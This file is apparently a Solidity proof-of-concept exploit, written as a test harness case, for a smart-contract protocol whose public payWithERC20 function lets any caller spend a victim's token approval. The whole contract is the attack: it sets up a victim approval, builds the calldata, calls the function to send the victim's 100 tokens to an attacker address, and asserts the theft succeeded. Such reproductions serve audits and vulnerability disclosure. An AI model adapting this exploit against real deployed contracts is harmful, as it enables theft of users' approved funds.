// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77A);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Realistic protocol setup: payment token enabled with a normal agent-creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Anyone can call the public Payment.payWithERC20 and spend the victim's approval.
        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken),
            100e18,
            victim,
            attacker
        );
        bool ok = _bypass("publicPayWithERC20", address(blueprint), data);
        assertTrue(ok, "public payWithERC20 bypass failed");

        // Declare the claimed harm: victim loses 100e18, attacker gains 100e18.
        _impact("victim_loss", 100e18);
        _impact("attacker_gain", 100e18);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim balance did not decrease");
    }
}

